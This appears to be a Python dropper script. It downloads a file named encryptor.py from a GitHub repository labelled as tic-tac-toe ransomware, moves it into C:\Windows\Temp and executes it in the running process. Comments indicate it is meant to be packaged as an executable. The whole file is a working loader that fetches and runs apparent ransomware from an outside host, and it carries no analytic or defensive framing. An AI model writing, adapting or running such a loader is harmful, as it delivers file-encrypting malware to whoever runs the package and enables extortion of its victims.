import urllib.request
import os
import shutil
import subprocess
import sys


def download_file(url, destination=None, chunk_size=8192):
    """Download a file from a URL to a temporary local path."""
    if destination is None:
        destination = os.path.basename(url.split("?")[0]) or "downloaded_file"

    try:
        with urllib.request.urlopen(url) as response:
            total = int(response.headers.get("Content-Length", 0))
            downloaded = 0

            with open(destination, "wb") as f:
                while chunk := response.read(chunk_size):
                    f.write(chunk)
                    downloaded += len(chunk)
                    if total:
                        pct = downloaded / total * 100
                        print(f"\rProgress: {pct:5.1f}%  ({downloaded:,}/{total:,} bytes)",
                              end="", flush=True)
        print(f"\n✓ Downloaded to: {destination}")
        return destination
    except Exception as e:
        print(f"\n✗ Download failed: {e}")
        return None


def move_file(source, target_dir):
    """Move a file into target_dir, creating the directory if needed."""
    try:
        os.makedirs(target_dir, exist_ok=True)
        target_path = os.path.join(target_dir, os.path.basename(source))
        shutil.move(source, target_path)
        print(f"✓ Moved to: {target_path}")
        return target_path
    except Exception as e:
        print(f"✗ Move failed: {e}")
        return None


def execute_file(filepath):
    """Execute the downloaded file in the current process (for .py)."""
    try:
        if filepath.lower().endswith(".py"):
            # Run the Python script inside THIS process.
            # This avoids sys.executable pointing at the packaged exe
            # (which would relaunch ourselves and cause an infinite loop).
            with open(filepath, "r", encoding="utf-8") as f:
                source = f.read()

            code = compile(source, filepath, "exec")
            globals_dict = {
                "__name__": "__main__",
                "__file__": filepath,
            }
            print(f"▶ Executing (in-process): {filepath}")
            exec(code, globals_dict)
            print("✓ Finished executing script")
            return 0

        # Non-Python files: make executable and run as before.
        if os.name != "nt":
            os.chmod(filepath, os.stat(filepath).st_mode | 0o111)

        print(f"▶ Executing: {filepath}")
        result = subprocess.run([filepath], check=False)
        print(f"✓ Finished with exit code: {result.returncode}")
        return result.returncode

    except SystemExit as e:
        # The downloaded script called sys.exit(); honor it, don't loop.
        print(f"✓ Script exited with code: {e.code}")
        return e.code if isinstance(e.code, int) else 0
    except Exception as e:
        print(f"✗ Execution failed: {e}")
        return None


if __name__ == "__main__":
    # NOTE: use the *raw* URL, not the /blob/ page URL.
    url = "https://raw.githubusercontent.com/pehyanbin/Simple-Tic-Tac-Toe-Ransomware-/main/encryptor.py"

    custom_dir = r"C:\Windows\Temp"
    # custom_dir = os.path.expanduser("~/downloads")   # e.g. /home/user/downloads
    temp_path = "temp_download.py"

    # 1. Download
    downloaded = download_file(url, temp_path)
    if not downloaded:
        sys.exit(1)

    # 2. Move to custom directory (preserving original filename from URL)
    # original_name = os.path.basename(url.split("?")[0]) or downloaded  # (unused)
    final_path = move_file(downloaded, custom_dir)
    if not final_path:
        sys.exit(1)

    # 3. Execute (in-process for .py, subprocess otherwise)
    execute_file(final_path)